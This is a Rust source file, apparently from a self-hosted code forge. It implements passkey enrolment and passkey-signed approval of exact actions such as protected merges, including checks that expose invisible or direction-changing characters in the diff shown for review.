//! Passkeys (mf-ys9.1): a person's own credential, which no agent token can stand in for. Two
//! uses: enrolling one, and approving one exact action (a merge of a commit that touches a
//! human-only path, say: mf-spl.1). The WebAuthn checks are src/webauthn.rs's.
//!
//! - Enrol: `mf passkey enrol` (a token, which may be an agent's acting for the person) asks for a
//!   one-time code, good for 10 minutes; the person opens `<origin>/ui/enrol?code=...` and their
//!   browser makes the passkey there. The code is the enrolment's only key, so it is single-use.
//! - Approve: something (mf itself, or `mf passkey approve`) asks for an approval of an action
//!   for a person; the person opens `<origin>/ui/approve/<id>`, sees the action, and signs a
//!   challenge bound to that exact text. mf keeps what was signed, so the approval can be checked
//!   again later by anyone with the person's public key.
//!
//! The pages and their two public endpoints each need no token: an enrolment needs its code, an
//! approval a passkey of the person it names. `[web]` in mf.toml says the origin and RP ID; without
//! it there are no passkeys.

use crate::config::{Principal, Root};
use crate::base::Error;
use crate::webauthn::{Credential, RelyingParty, b64u, decision_challenge, unb64u};
use serde_json::{Value, json};

/// `[web]` in mf.toml: where mf's pages are, which is what passkeys are bound to.
#[derive(Debug, Clone, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WebConfig {
    /// The origin the pages are served at, e.g. https://forge.prol.etari.at.
    pub origin: String,
    /// The WebAuthn RP ID: the origin's host, e.g. forge.prol.etari.at.
    pub rp_id: String,
}

impl WebConfig {
    pub fn load(root: &crate::config::Root) -> anyhow::Result<Option<WebConfig>> {
        use anyhow::Context;
        match crate::config::serve::optional_section(&root.config, "web")? {
            None => Ok(None),
            Some(v) => {
                let c: WebConfig = v.try_into().with_context(|| format!("{}: [web]", root.config.display()))?;
                let host = c.origin.split_once("://").map(|(_, h)| h.split([':', '/']).next().unwrap_or("")).unwrap_or("");
                if !(c.origin.starts_with("https://") || c.origin.starts_with("http://localhost")) {
                    anyhow::bail!("{}: [web] origin must be https:// (or http://localhost, for trying it out): browsers allow passkeys only there", root.config.display());
                }
                if host != c.rp_id {
                    anyhow::bail!("{}: [web] rp_id must be the origin's host ({host})", root.config.display());
                }
                Ok(Some(c))
            }
        }
    }

    fn rp(&self) -> RelyingParty {
        RelyingParty { rp_id: self.rp_id.clone(), origin: self.origin.clone() }
    }
}

const CODE_TTL: i64 = 600;
/// How long a free-text request stays open. A merge's has no end time (merge_asks.rs).
const APPROVAL_TTL: i64 = 3600;
/// How long the challenge of one signing works (mf-elq1).
const CHALLENGE_TTL: i64 = 300;
const SIGNIN_TTL: i64 = 300;
/// How long a browser stays signed in.
pub const SESSION_TTL: i64 = 12 * 3600;
/// The cookie a signed-in browser carries.
pub const SESSION_COOKIE: &str = "mf_session";

fn now() -> i64 {
    chrono::Utc::now().timestamp()
}

fn db(root: &Root) -> Result<rusqlite::Connection, Error> {
    crate::store::open(&root.dir).map_err(Error::Internal)
}

fn web(root: &Root) -> Result<WebConfig, Error> {
    WebConfig::load(root).map_err(Error::Internal)?.ok_or_else(|| Error::NotFound("no passkeys here: mf.toml has no [web]; add [web] with origin and rp_id to use passkeys and passkey approvals (docs/manual.md, Passkeys)".into()))
}

pub(crate) fn random_hex(n: usize) -> String {
    use rand::RngCore;
    let mut b = vec![0u8; n];
    rand::thread_rng().fill_bytes(&mut b);
    hex::encode(b)
}

fn user_handle(user: &str) -> String {
    use sha2::Digest;
    b64u(&sha2::Sha256::digest(format!("microforge-user\0{user}").as_bytes())[..16])
}

/// The person's passkeys.
fn credentials(c: &rusqlite::Connection, user: &str) -> Result<Vec<(Credential, String)>, Error> {
    let mut st = c.prepare("SELECT id, x, y, sign_count, name FROM passkeys WHERE user = ?1 ORDER BY created").map_err(|e| Error::Internal(e.into()))?;
    let rows = st
        .query_map([user], |r| {
            let id: String = r.get(0)?;
            let x: Vec<u8> = r.get(1)?;
            let y: Vec<u8> = r.get(2)?;
            Ok((id, x, y, r.get::<_, i64>(3)?, r.get::<_, String>(4)?))
        })
        .map_err(|e| Error::Internal(e.into()))?;
    let mut out = vec![];
    for row in rows {
        let (id, x, y, count, name) = row.map_err(|e| Error::Internal(e.into()))?;
        let (Ok(x), Ok(y), Ok(idb)) = (<[u8; 32]>::try_from(x), <[u8; 32]>::try_from(y), unb64u(&id)) else { continue };
        out.push((Credential { id: idb, x, y, sign_count: count as u32 }, name));
    }
    Ok(out)
}

fn principal_may(p: &Principal) -> Result<(), Error> {
    if p.read_only || p.runner_profile().is_some() {
        return Err(Error::Forbidden("this token can't manage passkeys or ask for approvals".into()));
    }
    Ok(())
}

/// Enrolling or deleting a passkey is a person's own act: only their own owner token, never one
/// naming an agent, and never a developer's, reader's or runner's.
fn principal_is_person(p: &Principal) -> Result<(), Error> {
    principal_may(p)?;
    if p.role != crate::config::Role::Owner || p.agent.is_some() || p.no_merge {
        return Err(Error::Forbidden("only a person's own owner token (not an agent's or a --no-merge one) can enrol or delete passkeys".into()));
    }
    Ok(())
}

/// `POST /api/passkeys/enrol`: a one-time code (10 minutes) for the token's person to enrol a passkey.
pub fn enrol_code(root: &Root, p: &Principal) -> Result<Value, Error> {
    principal_is_person(p)?;
    let w = web(root)?;
    let code = random_hex(24);
    let challenge: Vec<u8> = (0..32).map(|_| rand::random::<u8>()).collect();
    let expires = now() + CODE_TTL;
    db(root)?
        .execute("INSERT INTO passkey_codes (code, user, challenge, expires) VALUES (?1, ?2, ?3, ?4)", rusqlite::params![code, p.user, challenge, expires])
        .map_err(|e| Error::Internal(e.into()))?;
    Ok(json!({ "user": p.user, "url": format!("{}/ui/enrol?code={code}", w.origin), "expires": chrono::DateTime::from_timestamp(expires, 0).map(|t| t.to_rfc3339()) }))
}

fn live_code(c: &rusqlite::Connection, code: &str) -> Result<(String, Vec<u8>), Error> {
    let row: Option<(String, Vec<u8>, i64, i64)> = c
        .query_row("SELECT user, challenge, expires, used FROM passkey_codes WHERE code = ?1", [code], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)))
        .ok();
    match row {
        Some((user, ch, exp, 0)) if exp > now() => Ok((user, ch)),
        Some((_, _, _, 0)) => Err(Error::Forbidden("this enrolment link has expired: ask for a new one (mf passkey enrol)".into())),
        Some(_) => Err(Error::Forbidden("this enrolment link has been used".into())),
        None => Err(Error::NotFound("no such enrolment link".into())),
    }
}

/// `POST /api/passkeys/enrol/options` (public, with the code): what the browser's create() needs.
pub fn enrol_options(root: &Root, body: &Value) -> Result<Value, Error> {
    let w = web(root)?;
    let code = body.get("code").and_then(Value::as_str).ok_or_else(|| Error::BadRequest("code".into()))?;
    let c = db(root)?;
    let (user, challenge) = live_code(&c, code)?;
    let exclude: Vec<Value> = credentials(&c, &user)?.iter().map(|(k, _)| json!({ "type": "public-key", "id": b64u(&k.id) })).collect();
    Ok(json!({
        "challenge": b64u(&challenge),
        "rp": { "id": w.rp_id, "name": "microforge" },
        "user": { "id": user_handle(&user), "name": user, "displayName": user },
        "pubKeyCredParams": [{ "type": "public-key", "alg": -7 }],
        "authenticatorSelection": { "userVerification": "required", "residentKey": "preferred" },
        "excludeCredentials": exclude,
        "timeout": 120000,
    }))
}

/// `POST /api/passkeys/enrol/finish` (public, with the code): the browser's create() answer.
pub fn enrol_finish(root: &Root, body: &Value) -> Result<Value, Error> {
    let w = web(root)?;
    let s = |k: &str| body.get(k).and_then(Value::as_str).ok_or_else(|| Error::BadRequest(format!("{k} is required")));
    let code = s("code")?;
    let c = db(root)?;
    let (user, challenge) = live_code(&c, code)?;
    let cdj = unb64u(s("clientDataJSON")?).map_err(|e| Error::BadRequest(e.to_string()))?;
    let att = unb64u(s("attestationObject")?).map_err(|e| Error::BadRequest(e.to_string()))?;
    let cred = w.rp().verify_registration(&challenge, &cdj, &att).map_err(|e| Error::BadRequest(format!("the passkey didn't check out: {e}")))?;
    let name = body.get("name").and_then(Value::as_str).filter(|n| !n.trim().is_empty()).unwrap_or("passkey").chars().take(60).collect::<String>();
    let id = b64u(&cred.id);
    // Single use: the code is spent with the insert, in one transaction.
    let tx = c.unchecked_transaction().map_err(|e| Error::Internal(e.into()))?;
    if tx.execute("UPDATE passkey_codes SET used = 1 WHERE code = ?1 AND used = 0", [code]).map_err(|e| Error::Internal(e.into()))? != 1 {
        return Err(Error::Forbidden("this enrolment link has been used".into()));
    }
    tx.execute(
        "INSERT INTO passkeys (id, user, x, y, sign_count, name, created) VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7)",
        rusqlite::params![id, user, cred.x.to_vec(), cred.y.to_vec(), cred.sign_count as i64, name, crate::base::now()],
    )
    .map_err(|e| Error::BadRequest(format!("storing the passkey: {e}")))?;
    tx.commit().map_err(|e| Error::Internal(e.into()))?;
    crate::audit::append_file(&root.audit_path(), &user, "passkey_add", json!({ "user": user, "id": id, "name": name }))?;
    Ok(json!({ "user": user, "id": id, "name": name }))
}

/// `GET /api/passkeys`: the token's person's passkeys.
pub fn list(root: &Root, p: &Principal) -> Result<Value, Error> {
    let c = db(root)?;
    let mut st = c.prepare("SELECT id, name, created FROM passkeys WHERE user = ?1 ORDER BY created").map_err(|e| Error::Internal(e.into()))?;
    let rows: Vec<Value> = st
        .query_map([&p.user], |r| Ok(json!({ "id": r.get::<_, String>(0)?, "name": r.get::<_, String>(1)?, "created": r.get::<_, String>(2)? })))
        .map_err(|e| Error::Internal(e.into()))?
        .filter_map(|r| r.ok())
        .collect();
    Ok(json!(rows))
}

/// `DELETE /api/passkeys/<id>`: one of the token's person's passkeys.
pub fn revoke(root: &Root, p: &Principal, id: &str) -> Result<Value, Error> {
    principal_is_person(p)?;
    let n = db(root)?.execute("DELETE FROM passkeys WHERE id = ?1 AND user = ?2", rusqlite::params![id, p.user]).map_err(|e| Error::Internal(e.into()))?;
    if n == 0 {
        return Err(Error::NotFound(format!("{} has no passkey {id}", p.user)));
    }
    crate::audit::append_file(&root.audit_path(), &p.actor(), "passkey_revoke", json!({ "user": p.user, "id": id }))?;
    Ok(json!({ "revoked": id }))
}

/// Ask `user` (the token's person) to approve `action` with a passkey: the approval's id and page.
pub fn ask(root: &Root, user: &str, asked_by: &str, action: &str) -> Result<Value, Error> {
    ask_until(root, user, asked_by, action, now() + APPROVAL_TTL)
}

/// The page where approval `id` is given.
pub fn approval_url(root: &Root, id: &str) -> Result<String, Error> {
    Ok(format!("{}/ui/approve/{id}", web(root)?.origin))
}

/// As `ask`, waiting until `expires` (unix seconds) instead of an hour: a token's renewal waits
/// as long as the token lives (mf-hz1.6).
pub fn ask_until(root: &Root, user: &str, asked_by: &str, action: &str, expires: i64) -> Result<Value, Error> {
    let w = web(root)?;
    if action.trim().is_empty() || action.len() > 2000 {
        return Err(Error::BadRequest("action: what is to be approved, at most 2000 characters".into()));
    }
    let c = db(root)?;
    if credentials(&c, user)?.is_empty() {
        return Err(Error::Refused(json!({ "error": format!("{user} has no passkey to approve with: enrol one first with mf passkey enrol") })));
    }
    let id = random_hex(16);
    let nonce: Vec<u8> = (0..32).map(|_| rand::random::<u8>()).collect();
    let t = now();
    c.execute(
        "INSERT INTO approvals (id, user, action, asked_by, nonce, state, created, expires, kind) VALUES (?1, ?2, ?3, ?4, ?5, 'waiting', ?6, ?7, 'text')",
        rusqlite::params![id, user, action, asked_by, nonce, t, expires],
    )
    .map_err(|e| Error::Internal(e.into()))?;
    Ok(json!({ "id": id, "user": user, "action": action, "url": format!("{}/ui/approve/{id}", w.origin), "state": "waiting" }))
}

/// For mf's own checks (mf-spl.1): `user`'s approval of exactly `action`. Ok(id) if they gave
/// it; otherwise Err with the approval they're asked for, the waiting one if there is one, else
/// a new one. A merge's request has no end time, and there is one per branch (mf-elq1).
pub fn approval_for(root: &Root, user: &str, asked_by: &str, action: &str) -> Result<Result<String, Value>, Error> {
    let c = crate::merge_asks::db(root).map_err(Error::Internal)?;
    let found = |state: &str| -> Result<Option<String>, Error> {
        use rusqlite::OptionalExtension;
        c.query_row("SELECT id FROM approvals WHERE user = ?1 AND action = ?2 AND state = ?3 ORDER BY created DESC LIMIT 1", rusqlite::params![user, action, state], |r| r.get(0))
            .optional()
            .map_err(|e| Error::Internal(e.into()))
    };
    if let Some(id) = found("approved")? {
        if let Some(why) = merge_signable(root, action).refusal() {
            return Err(Error::Refused(json!({ "error": why })));
        }
        return Ok(Ok(id));
    }
    let waiting = |id: &str| -> Result<Value, Error> {
        Ok(json!({ "id": id, "user": user, "action": action, "url": approval_url(root, id)?, "state": "waiting" }))
    };
    let Some(m) = crate::merge_asks::parse(action) else {
        let live = crate::merge_asks::live(&c, Some(user)).map_err(|e| Error::Internal(e.into()))?;
        return match live.iter().find(|a| a.action == action) {
            Some(a) => waiting(&a.id).map(Err),
            None => ask(root, user, asked_by, action).map(Err),
        };
    };
    web(root)?;
    if action.len() > 2000 {
        return Err(Error::BadRequest("action: what is to be approved, at most 2000 characters".into()));
    }
    if credentials(&c, user)?.is_empty() {
        return Err(Error::Refused(json!({ "error": format!("{user} has no passkey to approve with: enrol one first with mf passkey enrol") })));
    }
    // An older mf signs with the row's nonce; a signing here replaces it with its own.
    let nonce: Vec<u8> = (0..32).map(|_| rand::random::<u8>()).collect();
    match crate::merge_asks::ask(&c, user, asked_by, action, &m, &random_hex(16), &nonce).map_err(|e| Error::Internal(e.into()))? {
        crate::merge_asks::Asked::Signed(id) => Ok(Ok(id)),
        crate::merge_asks::Asked::Waiting(id) => waiting(&id).map(Err),
    }
}

/// Moves a waiting approval of `user`'s from action text `from` to `to`, before anyone signed it
/// (a signing's challenge is for the text as it read then, so it is signed as retargeted). False
/// when none waits.
pub fn retarget_waiting(root: &Root, user: &str, from: &str, to: &str) -> Result<bool, Error> {
    let c = crate::merge_asks::db(root).map_err(Error::Internal)?;
    crate::merge_asks::retarget(&c, user, from, to).map_err(|e| Error::Internal(e.into()))
}

/// The person's approved actions that start with `prefix`, newest first (mf-1ta: an approved merge
/// of an earlier commit of the same branch).
pub fn approved_starting(root: &Root, user: &str, prefix: &str) -> Result<Vec<(String, String)>, Error> {
    let c = db(root)?;
    let mut st = c
        .prepare("SELECT id, action FROM approvals WHERE user = ?1 AND state = 'approved' AND substr(action, 1, length(?2)) = ?2 ORDER BY created DESC")
        .map_err(|e| Error::Internal(e.into()))?;
    let rows: Vec<(String, String)> = st.query_map(rusqlite::params![user, prefix], |r| Ok((r.get(0)?, r.get(1)?))).map_err(|e| Error::Internal(e.into()))?.filter_map(|r| r.ok()).collect();
    Ok(rows)
}

/// The approvals waiting for `user`'s passkey, newest first (mf-ys9.2's dashboard): for a merge,
/// one per branch, and only while it can be signed, or mf can't tell.
pub fn waiting_for(root: &Root, user: &str) -> Result<Vec<Value>, Error> {
    use crate::merge_asks::Standing;
    let c = crate::merge_asks::db(root).map_err(Error::Internal)?;
    let mut branches = std::collections::HashSet::new();
    let mut out = vec![];
    for a in crate::merge_asks::live(&c, Some(user)).map_err(|e| Error::Internal(e.into()))? {
        if let Some(m) = a.merge() {
            let stands = matches!(crate::merge_asks::standing(root, &c, &a, true), Standing::Open | Standing::Unreadable);
            // One that can never be signed as it is waits for nobody.
            if !stands || matches!(merge_signable(root, &a.action), Signable::No(_)) || !branches.insert((m.repo, m.git_ref)) {
                continue;
            }
        }
        out.push(json!({ "id": a.id, "action": a.action, "shown": spelled(&a.action), "asked_by": a.asked_by, "created": a.created, "url": format!("/ui/approve/{}", a.id) }));
    }
    Ok(out)
}

/// `POST /api/approvals {action}`: an approval the token's person is asked for.
pub fn ask_api(root: &Root, p: &Principal, body: &Value) -> Result<Value, Error> {
    principal_may(p)?;
    let action = body.get("action").and_then(Value::as_str).ok_or_else(|| Error::BadRequest("action: what is to be approved".into()))?;
    ask(root, &p.user, &p.actor(), action)
}

fn approval(c: &rusqlite::Connection, id: &str) -> Result<crate::merge_asks::Ask, Error> {
    crate::merge_asks::load(c, id).map_err(|e| Error::Internal(e.into()))?.ok_or_else(|| Error::NotFound(format!("no approval {id}")))
}

/// `GET /api/approvals/<id>`: its state (the token's person's own approvals only).
pub fn status(root: &Root, p: &Principal, id: &str) -> Result<Value, Error> {
    let c = db(root)?;
    let a = approval(&c, id)?;
    if a.user != p.user {
        return Err(Error::NotFound(format!("no approval {id}")));
    }
    let state = match &a.ended {
        Some(kind) => kind.clone(),
        None if a.state == "waiting" && a.expires <= now() => "expired".to_string(),
        None => a.state,
    };
    Ok(json!({ "id": id, "user": a.user, "action": a.action, "state": state }))
}

/// Whether approval `id` was given by `user` for exactly `action` (for mf's own checks).
#[allow(dead_code)]
pub fn approved(root: &Root, id: &str, user: &str, action: &str) -> Result<bool, Error> {
    let a = approval(&db(root)?, id)?;
    Ok(a.state == "approved" && a.user == user && a.action == action)
}

/// The state of `user`'s approval `id` of exactly `action`: waiting (still open), expired (also
/// ended: ask again), approved or refused. For the approvals seam's state check.
pub fn approval_state(root: &Root, user: &str, action: &str, id: &str) -> Result<&'static str, Error> {
    let a = approval(&db(root)?, id)?;
    if a.user != user || a.action != action {
        return Err(Error::NotFound(format!("no approval {id}")));
    }
    if a.state == "waiting" && a.expires <= now() {
        return Ok("expired");
    }
    if a.state == "approved"
        && let Some(why) = merge_signable(root, action).refusal()
    {
        return Err(Error::Refused(json!({ "error": why })));
    }
    Ok(match a.state.as_str() {
        "waiting" => "waiting",
        "approved" => "approved",
        _ => "refused",
    })
}

const SHOWN: usize = 400_000;

use crate::approvals::Signable;

/// Characters that can hide or reorder what a page shows, or that it shows as nothing.
fn unsafe_char_reason(ch: char) -> Option<&'static str> {
    let cp = ch as u32;
    if matches!(
        cp,
        0x00AD | 0x034F | 0x061C | 0x115F | 0x1160 | 0x17B4..=0x17B5 | 0x180B..=0x180F | 0x200B..=0x200F | 0x2028..=0x202E | 0x2060..=0x206F
            | 0x3164 | 0xFE00..=0xFE0F | 0xFEFF | 0xFFA0 | 0xFFF0..=0xFFFB | 0x1BCA0..=0x1BCA3 | 0x1D173..=0x1D17A | 0xE0000..=0xE0FFF
    ) {
        return Some("right-to-left or invisible formatting characters");
    }
    // A space that isn't the ordinary one, or a blank that looks like it: a shell doesn't split
    // words on it, so what reads as a comment may run.
    if matches!(cp, 0x00A0 | 0x1680 | 0x2000..=0x200A | 0x202F | 0x205F | 0x2800 | 0x3000) {
        return Some("spaces or blanks other than the ordinary space");
    }
    ch.is_control().then_some("control characters")
}

fn unsafe_text_reason(s: &str) -> Option<&'static str> {
    s.chars().find_map(unsafe_char_reason)
}

fn spelling(ch: char) -> String {
    format!("<U+{:04X}>", ch as u32)
}

/// One line of text with each such character written out.
fn spelled(s: &str) -> String {
    s.chars().map(|ch| if unsafe_char_reason(ch).is_some() { spelling(ch) } else { ch.to_string() }).collect()
}

/// A diff as it is shown: each such character but newline and tab written out, and where each
/// one stands, so the page can draw it apart from the same letters typed as text.
struct Marked {
    text: String,
    /// (byte offset, UTF-16 offset, length) of each written-out character in `text`.
    marks: Vec<(usize, usize, usize)>,
}

fn mark_hidden(diff: &str) -> Marked {
    let mut out = Marked { text: String::with_capacity(diff.len()), marks: vec![] };
    let mut units = 0;
    for ch in diff.chars() {
        if !matches!(ch, '\n' | '\t') && unsafe_char_reason(ch).is_some() {
            let s = spelling(ch);
            out.marks.push((out.text.len(), units, s.len()));
            units += s.len();
            out.text.push_str(&s);
        } else {
            units += ch.len_utf16();
            out.text.push(ch);
        }
    }
    out
}

fn plain_line(s: &str) -> String {
    let cleaned: String = s.chars().map(|ch| if unsafe_char_reason(ch).is_some() { ' ' } else { ch }).collect();
    let joined = cleaned.split_whitespace().collect::<Vec<_>>().join(" ");
    if joined.chars().count() > 200 {
        let mut out: String = joined.chars().take(200).collect();
        out.push('…');
        out
    } else {
        joined
    }
}

struct ReviewText {
    moves: String,
    diff: Marked,
}

/// What the approval page can show of a protected change, and whether it is whole and safe to sign.
enum ProtectedDiff {
    Whole(ReviewText),
    Cut { first: ReviewText, marked: usize, hidden_bytes: usize },
    Unshowable(String),
    /// git couldn't say now: nothing is signed, and nothing is concluded about the change.
    Unread(String),
}

impl ProtectedDiff {
    fn signable(&self) -> bool {
        matches!(self, ProtectedDiff::Whole(_))
    }

    fn shown(&self) -> Option<&ReviewText> {
        match self {
            ProtectedDiff::Whole(d) => Some(d),
            ProtectedDiff::Cut { first, .. } => Some(first),
            ProtectedDiff::Unshowable(_) | ProtectedDiff::Unread(_) => None,
        }
    }

    /// How many characters of the whole diff are written out.
    fn marked(&self) -> usize {
        match self {
            ProtectedDiff::Whole(d) => d.diff.marks.len(),
            ProtectedDiff::Cut { marked, .. } => *marked,
            _ => 0,
        }
    }

    fn note(&self) -> Option<String> {
        match self.marked() {
            0 => None,
            1 => Some("1 character in this diff can't be seen or changes how text reads. It is written out as a marked <U+…> code.".into()),
            n => Some(format!("{n} characters in this diff can't be seen or change how text reads. Each is written out as a marked <U+…> code.")),
        }
    }

    fn cut(&self) -> bool {
        matches!(self, ProtectedDiff::Cut { .. })
    }

    fn hidden_bytes(&self) -> Option<usize> {
        match self {
            ProtectedDiff::Cut { hidden_bytes, .. } => Some(*hidden_bytes),
            _ => None,
        }
    }

    fn problem(&self) -> Option<String> {
        match self {
            ProtectedDiff::Whole(_) => None,
            ProtectedDiff::Cut { first, hidden_bytes, .. } => Some(format!(
                "Only the first {} bytes of this protected diff are shown; {} bytes are not shown. This change has to be split to be approved.",
                first.moves.len() + first.diff.text.len(),
                hidden_bytes
            )),
            ProtectedDiff::Unshowable(why) | ProtectedDiff::Unread(why) => Some(why.clone()),
        }
    }
}

fn protected_diff(dir: &std::path::Path, base: &str, sha: &str, paths: &[String], moves: &[crate::policy::ExactMove]) -> ProtectedDiff {
    for p in paths.iter().chain(moves.iter().flat_map(|m| [&m.from, &m.to])) {
        if let Some(what) = unsafe_text_reason(p) {
            return ProtectedDiff::Unshowable(format!("mf can't show the protected change, so it can't be signed: a path in it contains {what}. Rename it."));
        }
    }
    let summarized: Vec<&str> = moves.iter().filter(|m| m.compact).flat_map(|m| [m.from.as_str(), m.to.as_str()]).collect();
    let compact: std::collections::HashSet<_> = summarized.iter().copied().collect();
    let mut patch_paths: Vec<_> = paths.iter().filter(|p| !compact.contains(p.as_str())).cloned().collect();
    patch_paths.extend(moves.iter().filter(|m| !m.compact).flat_map(|m| [m.from.clone(), m.to.clone()]));
    patch_paths.sort_unstable();
    patch_paths.dedup();
    // No pathspec would mean a diff of the whole repo. Here it means there is no patch to show.
    let patch = if patch_paths.is_empty() { Ok(vec![]) } else { crate::git::diff_of_paths_bytes(dir, base, sha, &patch_paths, &summarized) };
    let bytes = match patch {
        Ok(b) => b,
        Err(e) => {
            let why = plain_line(&format!("{e:#}"));
            let detail = if why.is_empty() { String::new() } else { format!(": {why}") };
            return ProtectedDiff::Unread(format!("mf can't show the protected change, so it can't be signed{detail}."));
        }
    };
    if bytes.contains(&0) {
        return ProtectedDiff::Unshowable("mf can't show the protected change, so it can't be signed: it contains binary data. Split that out of the change.".into());
    }
    let text = match String::from_utf8(bytes) {
        Ok(t) => t,
        Err(_) => return ProtectedDiff::Unshowable("mf can't show the protected change, so it can't be signed: it contains binary data or bytes that aren't text. Split that out of the change.".into()),
    };
    if text.is_empty() && !patch_paths.is_empty() {
        return ProtectedDiff::Unshowable("mf can't show the protected change, so it can't be signed: git returned no diff.".into());
    }
    limit_review(moves.iter().map(|m| {
        let boundary = if m.compact { "" } else { " (crosses the protected-path boundary)" };
        format!("From: {:?}\nTo:   {:?}\nBlob: {}  Mode: {}{boundary}\n\n", m.from, m.to, m.blob, m.mode)
    }), &text)
}

/// The summary and the patch share the same byte budget, measured as shown. A move entry is
/// indivisible: never cut off a path or show patch text after an omitted move.
fn limit_review(entries: impl Iterator<Item = String>, patch: &str) -> ProtectedDiff {
    let mut moves = String::new();
    let mut move_bytes = 0;
    for entry in entries {
        move_bytes += entry.len();
        if move_bytes <= SHOWN {
            moves.push_str(&entry);
        }
    }
    let mut diff = mark_hidden(patch);
    let total = move_bytes + diff.text.len();
    if total <= SHOWN {
        return ProtectedDiff::Whole(ReviewText { moves, diff });
    }
    let mut n = SHOWN.saturating_sub(move_bytes);
    while !diff.text.is_char_boundary(n) {
        n -= 1;
    }
    // A written-out character is shown whole or not at all.
    if let Some(&(at, ..)) = diff.marks.iter().find(|&&(at, _, len)| at < n && n < at + len) {
        n = at;
    }
    let hidden_bytes = total - moves.len() - n;
    let marked = diff.marks.len();
    diff.text.truncate(n);
    diff.marks.retain(|&(at, ..)| at < n);
    ProtectedDiff::Cut { first: ReviewText { moves, diff }, marked, hidden_bytes }
}

/// What the approval page shows of a merge action (mf-sxdi.2): exact moves, then the rest of the
/// protected change, then the branch's title, author, reviewer and links. mf works the change
/// and its digest out from the repo itself, never from the page, and says whether the digest is the
/// one the action (so the signature) names and whether the whole change can be shown: if not, the
/// person is told and it isn't approvable. Null for an action that is no merge.
fn merge_review(root: &Root, action: &str) -> Value {
    let Some((git_ref, sha, repo, digest)) = crate::policy::parse_merge_action(action) else { return Value::Null };
    let Ok(dir) = crate::base::repo(root, &repo) else { return json!({ "repo": repo, "ref": git_ref, "sha": sha, "diff_ok": false, "problem": "that repo is gone" }) };
    // What can't be worked out is "unread"; a refusal of mf's own is about the change itself.
    let failed = |what: &str, e: Error| json!({ "repo": repo, "ref": git_ref, "sha": sha, "diff_ok": false, "unread": !matches!(e, Error::Refused(_)), "problem": format!("mf can't work out the protected {what}: {e:?}") });
    let main = match crate::git::resolve(&dir, crate::base::MAIN) {
        Ok(m) => m,
        Err(e) => return failed("files", Error::Internal(e)),
    };
    let paths = match crate::policy::human_only_changes(&dir, main.as_deref(), &sha) {
        Ok(p) => p,
        Err(e) => {
            let mut said = failed("files", e);
            // A policy that can't be read is main's trouble and nothing about this change.
            if crate::policy::human_only(&dir).is_err() {
                said["unread"] = json!(true);
            }
            return said;
        }
    };
    // The diff shown, the paths and the digest all from one base (mf-o17n): what the branch
    // itself changes in its protected files, the change the signature covers.
    let (base, change) = match crate::policy::protected_base(&dir, main.as_deref(), &sha).and_then(|b| crate::policy::protected_change(&dir, &b, &sha, &paths).map(|d| (b, d))) {
        Ok(x) => x,
        Err(e) => return failed("change", e),
    };
    let now = change.digest;
    let shown = protected_diff(&dir, &base, &sha, &paths, &change.moves);
    let mut problems = vec![];
    if now != digest {
        problems.push("The protected change no longer matches what this approval names. Ask again.".to_string());
    }
    if paths.is_empty() {
        problems.push("this request no longer names a protected change: ask again.".to_string());
    }
    // The person signs the action's text: none of it may hide or reorder the rest.
    let named = unsafe_text_reason(action);
    if let Some(what) = named {
        problems.push(format!("mf can't sign this: the branch or a protected path named in it contains {what}. Rename it."));
    }
    if let Some(p) = shown.problem() {
        problems.push(p);
    }
    let problem = if problems.is_empty() { Value::Null } else { json!(problems.join(" ")) };
    let diff_ok = now == digest && !paths.is_empty() && named.is_none() && shown.signable();
    let unread = matches!(shown, ProtectedDiff::Unread(_)) && now == digest && named.is_none();
    let branch = git_ref.trim_start_matches("refs/heads/");
    let (title, commit_author) = crate::git::subject_and_author(&dir, &sha).unwrap_or_default();
    let c = db(root).ok();
    let author = c.as_ref().and_then(|c| crate::store::branch_owner(c, &repo, &git_ref).ok().flatten()).unwrap_or_else(|| commit_author.clone());
    let reviewer = c.as_ref().and_then(|c| crate::store::branch_caller(c, &repo, &git_ref, "reviewer").ok().flatten()).map(|(p, _)| p.rsplit('/').next().unwrap_or(&p).to_string());
    // Who pushed it (the recorded wicket caller's agent, else the branch's owner) and who the head's
    // message credits (mf-d9bo): with a repo's `commit_author` the commit's own author is one name.
    let pushed_by = c.as_ref().and_then(|c| crate::store::branch_caller(c, &repo, &git_ref, "pusher").ok().flatten()).map(|(p, _)| p.rsplit('/').next().unwrap_or(&p).to_string()).or_else(|| c.as_ref().and_then(|c| crate::store::branch_owner(c, &repo, &git_ref).ok().flatten()));
    let co_authors = branch_credits(&dir, main.as_deref(), &sha);
    let origin = web(root).map(|w| w.origin.trim_end_matches('/').to_string()).unwrap_or_default();
    let summarized: std::collections::HashSet<_> = change.moves.iter().filter(|m| m.compact).flat_map(|m| [&m.from, &m.to]).collect();
    let display_paths = paths.iter().filter(|p| shown.shown().is_none() || !summarized.contains(p)).map(|p| spelled(p)).collect::<Vec<_>>();
    json!({
        "repo": repo, "ref": git_ref, "branch": spelled(branch), "sha": sha, "paths": display_paths,
        "moves": shown.shown().map(|d| &d.moves), "diff": shown.shown().map(|d| &d.diff.text), "diff_cut": shown.cut(),
        "diff_marks": shown.shown().map(|d| d.diff.marks.iter().map(|&(_, at, len)| [at, len]).collect::<Vec<_>>()), "diff_note": shown.note(), "unread": unread,
        "diff_hidden_bytes": shown.hidden_bytes(),
        "digest": now, "diff_ok": diff_ok, "problem": problem,
        "title": spelled(&title), "author": spelled(&author), "commit_author": spelled(&commit_author), "pushed_by": pushed_by.map(|p| spelled(&p)), "co_authors": co_authors.iter().map(|c| spelled(c)).collect::<Vec<_>>(), "reviewer": reviewer.map(|r| spelled(&r)),
        "links": { "review": format!("{origin}/ui/review/{repo}/{branch}"), "diff": format!("{origin}/ui/review/{repo}/{branch}") },
    })
}

/// The one check for whether a protected merge may be signed now: the exact `diff_ok` the approval
/// page's button uses, and the same check for every server path that accepts a signature or an
/// approval of a protected merge. The reason is the page's own explanation.
pub(crate) fn merge_signable(root: &Root, action: &str) -> Signable {
    if crate::policy::parse_merge_action(action).is_none() {
        return Signable::Yes;
    }
    let r = merge_review(root, action);
    if r["diff_ok"].as_bool() == Some(true) {
        return Signable::Yes;
    }
    let why = r["problem"]
        .as_str()
        .filter(|s| !s.is_empty())
        .unwrap_or("mf can't show the protected change, so it can't be signed.")
        .to_string();
    if r["unread"].as_bool() == Some(true) { Signable::Unread(why) } else { Signable::No(why) }
}

/// Everyone the branch's own commits credit (mf-d9bo), once each in any spelling of case: their
/// authors, then the `Co-authored-by` lines of their messages.
